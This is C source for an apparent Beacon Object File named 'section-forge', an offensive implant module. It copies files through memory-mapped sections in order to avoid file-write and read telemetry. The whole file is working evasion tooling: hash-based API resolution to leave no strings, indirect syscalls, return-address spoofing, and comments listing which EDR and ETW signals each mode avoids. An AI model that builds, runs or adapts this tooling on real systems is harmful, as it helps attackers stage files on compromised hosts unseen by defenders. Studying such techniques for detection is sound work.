/*
 * section-forge -- Section-backed file copy exploiting NtExtendSection
 *                  (MmExtendSection kernel path) for local file transfer
 *                  without NtWriteFile.
 *
 * Novel primitive chain:
 *
 *   EXTEND mode: Creates a 1-byte file-backed section, maps with
 *   MEM_RESERVE (large VA reservation), then grows the backing file
 *   via NtExtendSection.  The kernel path MmExtendSection calls
 *   FsRtlSetFileSize to grow the backing file, then
 *   MiAllocateExtendSubsections + MiAppendSubsectionChain to commit
 *   previously reserved pages.  Data written through the mapped view
 *   is flushed by the Modified Page Writer (System PID 4).
 *   Zero NtWriteFile IRPs to destination.
 *
 *   PAGING mode: Maps source as a PAGE_READONLY section, creates
 *   destination section at source size (kernel auto-grows dest file
 *   via MaximumSize > file size), maps both, and copies view-to-view.
 *   Dirty destination pages flushed by the Modified Page Writer as
 *   System PID 4.  Zero NtWriteFile IRPs to destination.
 *
 * Both modes: source is read via section-mapped page faults handled
 * entirely by the Memory Manager (MmAccessFault).  Zero IRP_MJ_READ
 * events generated for the source file.
 *
 * All NT APIs resolved via PEB walk + DJB2 hash (zero string residue).
 * All syscalls dispatched via Hell's Hall SSN resolution + indirect
 * syscall gadget in ntdll.  Return-address spoofing on all calls
 * except NtCreateFile (11-param, exceeds SCALL10 limit).
 *
 * Args (operator):
 *   1. short:    mode (0=extend, 1=paging)
 *   2. z-string: source file path (DOS path)
 *   3. z-string: destination file path (DOS path)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

typedef struct {
    LARGE_INTEGER EndOfFile;
} BOF_EOF_INFO;

typedef struct {
    LARGE_INTEGER AllocationSize;
    LARGE_INTEGER EndOfFile;
    ULONG         NumberOfLinks;
    BOOLEAN       DeletePending;
    BOOLEAN       Directory;
} BOF_STD_INFO;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define BOF_OBJ_CI              0x00000040u   /* OBJ_CASE_INSENSITIVE       */
#define BOF_FILE_OPEN           1u
#define BOF_FILE_OVERWRITE_IF   5u
#define BOF_FILE_SYNC_NONALERT  0x00000020u   /* FILE_SYNCHRONOUS_IO_NONALERT */
#define BOF_FILE_NON_DIR        0x00000040u   /* FILE_NON_DIRECTORY_FILE     */
#define BOF_FILE_STD_INFO_CLS   5u            /* FileStandardInformation     */
#define BOF_FILE_EOF_INFO_CLS   20u           /* FileEndOfFileInformation    */

#ifndef SEC_COMMIT
#define SEC_COMMIT              0x08000000u
#endif

#ifndef MEM_RESERVE
#define MEM_RESERVE             0x00002000u
#endif

/* Section access rights */
#define SECT_MAP_READ           0x0004u
#define SECT_MAP_WRITE          0x0002u
#define SECT_EXTEND             0x0010u
#define SECT_QUERY              0x0001u

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Additional DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtCreateFile           0x15a5ecdbu
#define H_NtOpenFile             0xc29c5019u
#define H_NtSetInformationFile   0x6e88b479u
#define H_NtQueryInformationFile 0x4725f863u
#define H_NtFlushVirtualMemory   0xf6571d09u
#define H_NtExtendSection        0xce0ccc84u

/* ======================================================================
 * NtCreateFile has 11 parameters -- exceeds the SCALL10 spoof limit.
 * Dispatch through sc_stub (indirect syscall) without the spoof
 * trampoline.  NtCreateFile fires IRP_MJ_CREATE which is unavoidable
 * and benign, so the absence of return-address spoofing on this
 * single call is acceptable.
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((NTSTATUS (*)(ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR))sc_stub)( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else  /* TEST or x86 -- direct call to resolved function address */

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11))

#endif

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Build NT object path (\??\<dos_path>) from operator-supplied DOS path. */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax,
                         BOF_USTR *us)
{
    int i, pos = 0;
    if (bufMax < 6) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/* Open a file read-only via NtOpenFile. */
static NTSTATUS open_file_ro(SC_ENTRY *sc_of, BOF_OA *oa, HANDLE *pFile)
{
    BOF_IOSB iosb;
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    return ISYSCALL6(sc_of,
        pFile,
        GENERIC_READ | SYNCHRONIZE,
        oa,
        &iosb,
        FILE_SHARE_READ,
        BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR);
}

/* Query file size via FileStandardInformation. */
static NTSTATUS query_file_size(SC_ENTRY *sc_qi, HANDLE hFile, LONGLONG *pSize)
{
    BOF_STD_INFO fsi;
    BOF_IOSB iosb;
    NTSTATUS st;
    bof_zero((volatile BYTE *)&fsi, sizeof(fsi));
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL5(sc_qi,
        hFile, &iosb, &fsi, sizeof(fsi), BOF_FILE_STD_INFO_CLS);
    if (st == 0)
        *pSize = fsi.EndOfFile.QuadPart;
    return st;
}

/* Map a section view into the current process. */
static NTSTATUS map_view(SC_ENTRY *sc_mv, HANDLE hSec,
                         PVOID *pView, SIZE_T *pViewSz,
                         ULONG allocType, ULONG protect)
{
    *pView   = NULL;
    *pViewSz = 0;
    return ISYSCALL10(sc_mv,
        hSec,
        (HANDLE)(LONG_PTR)-1,          /* NtCurrentProcess */
        pView,
        0, 0, NULL,                    /* ZeroBits, CommitSize, Offset */
        pViewSz,
        1,                             /* ViewShare */
        allocType,
        protect);
}

/* Map a section view with explicit view size (for MEM_RESERVE). */
static NTSTATUS map_view_reserve(SC_ENTRY *sc_mv, HANDLE hSec,
                                 PVOID *pView, SIZE_T viewSz,
                                 ULONG protect)
{
    *pView = NULL;
    return ISYSCALL10(sc_mv,
        hSec,
        (HANDLE)(LONG_PTR)-1,          /* NtCurrentProcess */
        pView,
        0, 0, NULL,                    /* ZeroBits, CommitSize, Offset */
        &viewSz,
        1,                             /* ViewShare */
        MEM_RESERVE,
        protect);
}

/* ======================================================================
 * EXTEND mode (mode 0)
 *
 * Source: NtOpenFile -> NtQueryInformationFile -> NtCreateSection ->
 *         NtMapViewOfSection(RO) -- read via page faults (zero IRPs).
 *
 * Dest:   NtCreateFile -> NtSetInformationFile(EOF=1) ->
 *         NtCreateSection(MaxSize=1, EXTEND_SIZE) ->
 *         NtMapViewOfSection(MEM_RESERVE, viewSize=srcSize+0x10000) ->
 *         NtExtendSection(newSize=srcSize) ->
 *         memcpy(dstView, srcView) ->
 *         NtFlushVirtualMemory -> cleanup.
 *
 * Key undocumented behavior: NtExtendSection calls MmExtendSection,
 * which calls FsRtlSetFileSize to grow the backing file, then
 * MiAllocateExtendSubsections + MiAppendSubsectionChain.  Previously
 * reserved pages in the MEM_RESERVE view auto-commit as the section
 * grows.
 *
 * ETW-TI: Zero WRITEVM_REMOTE, zero ALLOCVM_REMOTE (all local).
 * Minifilter: IRP_MJ_CREATE on both files.  Zero IRP_MJ_WRITE to
 * destination.  Zero IRP_MJ_READ from source.
 * ====================================================================== */

static NTSTATUS do_extend(
    SC_ENTRY *sc_cf, SC_ENTRY *sc_of, SC_ENTRY *sc_cs, SC_ENTRY *sc_mv,
    SC_ENTRY *sc_uv, SC_ENTRY *sc_fv, SC_ENTRY *sc_si, SC_ENTRY *sc_qi,
    SC_ENTRY *sc_es, SC_ENTRY *sc_cl,
    BOF_OA *srcOa, BOF_OA *dstOa)
{
    HANDLE   hSrcFile = NULL, hDstFile = NULL;
    HANDLE   hSrcSec  = NULL, hDstSec  = NULL;
    PVOID    srcView  = NULL, dstView  = NULL;
    SIZE_T   srcViewSz = 0;
    LONGLONG srcSize;
    NTSTATUS st;
    BOF_IOSB iosb;
    LARGE_INTEGER secSz;

    /* ---- Source: open, query size, map RO section ---- */
    st = open_file_ro(sc_of, srcOa, &hSrcFile);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        return st;
    }

    st = query_file_size(sc_qi, hSrcFile, &srcSize);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto ext_cleanup;
    }

    if (srcSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, "empty src");
        st = (NTSTATUS)0xC000000Du; /* STATUS_NO_SUCH_FILE equiv */
        goto ext_cleanup;
    }

    if (srcSize > 0x7FFFFFFFL) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        st = (NTSTATUS)0xC0000023L; /* STATUS_BUFFER_TOO_SMALL equiv */
        goto ext_cleanup;
    }

    st = ISYSCALL7(sc_cs,
        &hSrcSec,
        SECT_MAP_READ | SECT_QUERY,
        NULL,
        NULL,                               /* Size from file */
        PAGE_READONLY,
        SEC_COMMIT,
        hSrcFile);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto ext_cleanup;
    }

    st = map_view(sc_mv, hSrcSec, &srcView, &srcViewSz, 0, PAGE_READONLY);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto ext_cleanup;
    }

    /* ---- Destination: create file, set initial 1-byte size ---- */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL11(sc_cf,
        &hDstFile,
        GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
        dstOa,
        &iosb,
        NULL,                               /* AllocationSize */
        FILE_ATTRIBUTE_NORMAL,
        0,                                  /* ShareAccess (exclusive) */
        BOF_FILE_OVERWRITE_IF,
        BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
        NULL,
        0);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto ext_cleanup;
    }

    /* Set initial file size to 1 byte (section creation needs non-zero). */
    {
        BOF_EOF_INFO eof;
        eof.EndOfFile.QuadPart = 1;
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(sc_si,
            hDstFile, &iosb, &eof, sizeof(eof), BOF_FILE_EOF_INFO_CLS);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
            goto ext_cleanup;
        }
    }

    /* ---- Create section backed by dest, MaximumSize=1 ---- */
    secSz.QuadPart = 1;
    st = ISYSCALL7(sc_cs,
        &hDstSec,
        SECT_MAP_READ | SECT_MAP_WRITE | SECT_EXTEND | SECT_QUERY,
        NULL,
        &secSz,
        PAGE_READWRITE,
        SEC_COMMIT,
        hDstFile);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
        goto ext_cleanup;
    }

    /* ---- Map with MEM_RESERVE: reserve VA for srcSize + 64KB ---- */
    {
        SIZE_T reserveSz = (SIZE_T)srcSize + 0x10000;
        st = map_view_reserve(sc_mv, hDstSec, &dstView, reserveSz,
                              PAGE_READWRITE);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e8: 0x%08lx", (unsigned long)st);
            goto ext_cleanup;
        }
    }

    /* ---- NtExtendSection: grow backing file to srcSize ---- */
    {
        LARGE_INTEGER newSz;
        newSz.QuadPart = srcSize;
        st = ISYSCALL2(sc_es, hDstSec, &newSz);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e9: 0x%08lx", (unsigned long)st);
            goto ext_cleanup;
        }
    }

    /* ---- Copy source -> dest through mapped views ---- */
    bof_cpy((volatile BYTE *)dstView, (const BYTE *)srcView, (SIZE_T)srcSize);

    /* ---- Flush dirty pages to disk ---- */
    {
        PVOID  fBase = dstView;
        SIZE_T fSize = (SIZE_T)srcSize;
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL4(sc_fv,
            (HANDLE)(LONG_PTR)-1, &fBase, &fSize, &iosb);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e10: 0x%08lx", (unsigned long)st);
            goto ext_cleanup;
        }
    }

    /* ---- Success ---- */
    ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, dstView);  dstView  = NULL;
    ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, srcView);  srcView  = NULL;
    ISYSCALL1(sc_cl, hDstSec);                          hDstSec  = NULL;
    ISYSCALL1(sc_cl, hSrcSec);                          hSrcSec  = NULL;
    ISYSCALL1(sc_cl, hDstFile);                         hDstFile = NULL;
    ISYSCALL1(sc_cl, hSrcFile);                         hSrcFile = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "extend %lld", srcSize);
    return 0;

ext_cleanup:
    if (dstView)  ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, dstView);
    if (srcView)  ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, srcView);
    if (hDstSec)  ISYSCALL1(sc_cl, hDstSec);
    if (hSrcSec)  ISYSCALL1(sc_cl, hSrcSec);
    if (hDstFile) ISYSCALL1(sc_cl, hDstFile);
    if (hSrcFile) ISYSCALL1(sc_cl, hSrcFile);
    return st;
}

/* ======================================================================
 * PAGING mode (mode 1)
 *
 * Source: NtOpenFile -> NtQueryInformationFile -> NtCreateSection(RO) ->
 *         NtMapViewOfSection(RO) -- read via page faults (zero IRPs).
 *
 * Dest:   NtCreateFile -> NtCreateSection(RW, MaxSize=srcSize, kernel
 *         auto-grows dest) -> NtMapViewOfSection(RW) ->
 *         memcpy(dstView, srcView) -> NtFlushVirtualMemory -> cleanup.
 *
 * ETW-TI: Zero WRITEVM_REMOTE, zero ALLOCVM_REMOTE (all local).
 * Minifilter: IRP_MJ_CREATE on both files.  Zero IRP_MJ_WRITE to
 * destination.  Zero IRP_MJ_READ from source.
 * ====================================================================== */

static NTSTATUS do_paging(
    SC_ENTRY *sc_cf, SC_ENTRY *sc_of, SC_ENTRY *sc_cs, SC_ENTRY *sc_mv,
    SC_ENTRY *sc_uv, SC_ENTRY *sc_fv, SC_ENTRY *sc_qi, SC_ENTRY *sc_cl,
    BOF_OA *srcOa, BOF_OA *dstOa)
{
    HANDLE   hSrcFile = NULL, hDstFile = NULL;
    HANDLE   hSrcSec  = NULL, hDstSec  = NULL;
    PVOID    srcView  = NULL, dstView  = NULL;
    SIZE_T   srcViewSz = 0, dstViewSz = 0;
    LONGLONG srcSize;
    NTSTATUS st;
    BOF_IOSB iosb;
    LARGE_INTEGER secSz;

    /* ---- Source: open, query size ---- */
    st = open_file_ro(sc_of, srcOa, &hSrcFile);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        return st;
    }

    st = query_file_size(sc_qi, hSrcFile, &srcSize);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto pg_cleanup;
    }

    if (srcSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, "empty src");
        st = (NTSTATUS)0xC000000Du;
        goto pg_cleanup;
    }

    if (srcSize > 0x7FFFFFFFL) {
        BeaconPrintf(CALLBACK_ERROR, "too large");
        st = (NTSTATUS)0xC0000023L;
        goto pg_cleanup;
    }

    /* ---- Source: section + map RO ---- */
    secSz.QuadPart = srcSize;
    st = ISYSCALL7(sc_cs,
        &hSrcSec,
        SECT_MAP_READ | SECT_QUERY,
        NULL,
        &secSz,
        PAGE_READONLY,
        SEC_COMMIT,
        hSrcFile);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto pg_cleanup;
    }

    st = map_view(sc_mv, hSrcSec, &srcView, &srcViewSz, 0, PAGE_READONLY);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto pg_cleanup;
    }

    /* ---- Destination: create file ---- */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL11(sc_cf,
        &hDstFile,
        GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
        dstOa,
        &iosb,
        NULL,                               /* AllocationSize */
        FILE_ATTRIBUTE_NORMAL,
        0,                                  /* ShareAccess (exclusive) */
        BOF_FILE_OVERWRITE_IF,
        BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
        NULL,
        0);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto pg_cleanup;
    }

    /* ---- Destination: section at srcSize (auto-grows file) ---- */
    secSz.QuadPart = srcSize;
    st = ISYSCALL7(sc_cs,
        &hDstSec,
        SECT_MAP_READ | SECT_MAP_WRITE | SECT_QUERY,
        NULL,
        &secSz,
        PAGE_READWRITE,
        SEC_COMMIT,
        hDstFile);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
        goto pg_cleanup;
    }

    /* ---- Map destination RW ---- */
    st = map_view(sc_mv, hDstSec, &dstView, &dstViewSz, 0, PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
        goto pg_cleanup;
    }

    /* ---- View-to-view copy ---- */
    bof_cpy((volatile BYTE *)dstView, (const BYTE *)srcView, (SIZE_T)srcSize);

    /* ---- Flush dirty pages to disk ---- */
    {
        PVOID  fBase = dstView;
        SIZE_T fSize = (SIZE_T)srcSize;
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL4(sc_fv,
            (HANDLE)(LONG_PTR)-1, &fBase, &fSize, &iosb);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e8: 0x%08lx", (unsigned long)st);
            goto pg_cleanup;
        }
    }

    /* ---- Success ---- */
    ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, dstView);  dstView  = NULL;
    ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, srcView);  srcView  = NULL;
    ISYSCALL1(sc_cl, hDstSec);                          hDstSec  = NULL;
    ISYSCALL1(sc_cl, hSrcSec);                          hSrcSec  = NULL;
    ISYSCALL1(sc_cl, hDstFile);                         hDstFile = NULL;
    ISYSCALL1(sc_cl, hSrcFile);                         hSrcFile = NULL;
    BeaconPrintf(CALLBACK_OUTPUT, "paging %lld", srcSize);
    return 0;

pg_cleanup:
    if (dstView)  ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, dstView);
    if (srcView)  ISYSCALL2(sc_uv, (HANDLE)(LONG_PTR)-1, srcView);
    if (hDstSec)  ISYSCALL1(sc_cl, hDstSec);
    if (hSrcSec)  ISYSCALL1(sc_cl, hSrcSec);
    if (hDstFile) ISYSCALL1(sc_cl, hDstFile);
    if (hSrcFile) ISYSCALL1(sc_cl, hSrcFile);
    return st;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    datap       parser;
    short       mode;
    char       *srcPath = NULL, *dstPath = NULL;
    int         srcLen  = 0,     dstLen  = 0;

    PVOID       ntdll   = NULL;

    /* Syscall entries */
    SC_ENTRY    sc_cf;          /* NtCreateFile            */
    SC_ENTRY    sc_of;          /* NtOpenFile              */
    SC_ENTRY    sc_cs;          /* NtCreateSection         */
    SC_ENTRY    sc_mv;          /* NtMapViewOfSection      */
    SC_ENTRY    sc_uv;          /* NtUnmapViewOfSection    */
    SC_ENTRY    sc_fv;          /* NtFlushVirtualMemory    */
    SC_ENTRY    sc_si;          /* NtSetInformationFile    */
    SC_ENTRY    sc_qi;          /* NtQueryInformationFile  */
    SC_ENTRY    sc_es;          /* NtExtendSection         */
    SC_ENTRY    sc_cl;          /* NtClose                 */

    NTSTATUS    st;

    wchar_t     srcNtPath[520], dstNtPath[520];
    BOF_USTR    srcUs, dstUs;
    BOF_OA      srcOa, dstOa;

    /* Null-args guard (COFFLoader passes go(NULL, 0) with no arguments). */
    if (!args || len < 2) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode    = BeaconDataShort(&parser);
    srcPath = BeaconDataExtract(&parser, &srcLen);
    dstPath = BeaconDataExtract(&parser, &dstLen);

    if (!srcPath || srcLen <= 1 || !dstPath || dstLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "usage: <mode> <src> <dst>");
        g_init = 0; return;
    }

    if (mode < 0 || mode > 1) {
        BeaconPrintf(CALLBACK_ERROR, "mode: 0=extend, 1=paging");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtCreateFile,           &sc_cf) ||
        !sc_resolve(ntdll, H_NtOpenFile,             &sc_of) ||
        !sc_resolve(ntdll, H_NtCreateSection,        &sc_cs) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,     &sc_mv) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection,   &sc_uv) ||
        !sc_resolve(ntdll, H_NtFlushVirtualMemory,   &sc_fv) ||
        !sc_resolve(ntdll, H_NtSetInformationFile,   &sc_si) ||
        !sc_resolve(ntdll, H_NtQueryInformationFile, &sc_qi) ||
        !sc_resolve(ntdll, H_NtExtendSection,        &sc_es) ||
        !sc_resolve(ntdll, H_NtClose,                &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build NT object paths ------------------------------------- */
    if (!build_nt_path(srcPath, srcLen, srcNtPath, 520, &srcUs) ||
        !build_nt_path(dstPath, dstLen, dstNtPath, 520, &dstUs)) {
        BeaconPrintf(CALLBACK_ERROR, "path failed");
        g_init = 0; return;
    }

    bof_zero((volatile BYTE *)&srcOa, sizeof(srcOa));
    srcOa.Length     = sizeof(srcOa);
    srcOa.ObjectName = &srcUs;
    srcOa.Attributes = BOF_OBJ_CI;

    bof_zero((volatile BYTE *)&dstOa, sizeof(dstOa));
    dstOa.Length     = sizeof(dstOa);
    dstOa.ObjectName = &dstUs;
    dstOa.Attributes = BOF_OBJ_CI;

    /* ---- Dispatch by mode ------------------------------------------ */
    if (mode == 0) {
        st = do_extend(&sc_cf, &sc_of, &sc_cs, &sc_mv, &sc_uv, &sc_fv,
                        &sc_si, &sc_qi, &sc_es, &sc_cl,
                        &srcOa, &dstOa);
    } else {
        st = do_paging(&sc_cf, &sc_of, &sc_cs, &sc_mv, &sc_uv, &sc_fv,
                        &sc_qi, &sc_cl,
                        &srcOa, &dstOa);
    }

    if (st != 0 && st != (NTSTATUS)0xC000000D && st != (NTSTATUS)0xC0000023)
        BeaconPrintf(CALLBACK_ERROR, "op: 0x%08lx", (unsigned long)st);

    g_init = 0;
#endif /* _WIN64 */
}
